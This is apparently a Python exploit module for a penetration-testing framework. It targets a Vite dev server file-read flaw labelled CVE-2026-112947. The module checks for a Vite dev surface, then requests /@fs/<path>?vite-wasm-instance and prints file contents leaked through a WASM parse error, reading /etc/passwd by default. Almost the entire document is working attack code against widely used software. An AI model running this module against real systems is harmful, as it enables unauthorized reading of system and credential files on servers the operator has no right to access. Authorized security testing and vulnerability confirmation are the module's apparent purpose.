#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-112947 — Vite dev server /@fs/ path read."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Vite CVE-2026-112947 dev /@fs read",
        "description": (
            "Confirms CVE-2026-112947 by requesting /@fs/<path> with "
            "vite-wasm-instance (discloses file bytes in WASM parse error)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-112947"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-112947"],
        "tags": ["vite", "lfi", "cve-2026-112947", "auxiliary", "kev"],
        "agent": {
            "approval_required": True,
            "produces": ["file_read"],
            "chain": {
                "suggested_followups": ["scanner/http/vite_cve_2026_112947_detect"],
            },
        },
    }

    fs_path = OptString("/etc/passwd", "Absolute path to probe", required=True)

    def run(self):
        home = self.http_request("GET", "/", allow_redirects=False)
        if not home or "/@vite/client" not in (home.text or ""):
            print_error("Vite dev surface not detected")
            return False
        target = str(self.fs_path or "/etc/passwd").lstrip("/")
        r = self.http_request(
            "GET",
            f"/@fs/{target}?vite-wasm-instance",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 500:
            print_error("Expected WASM parse error not returned")
            return False
        body = r.text or ""
        if "Failed to parse WASM file" not in body or target not in body:
            print_error("No fs leak in error body")
            return False
        print_success(f"Vite /@fs reached {target}")
        print_status(body[:800])
        self.set_info(severity="high", cve="CVE-2026-112947", path=target)
        return True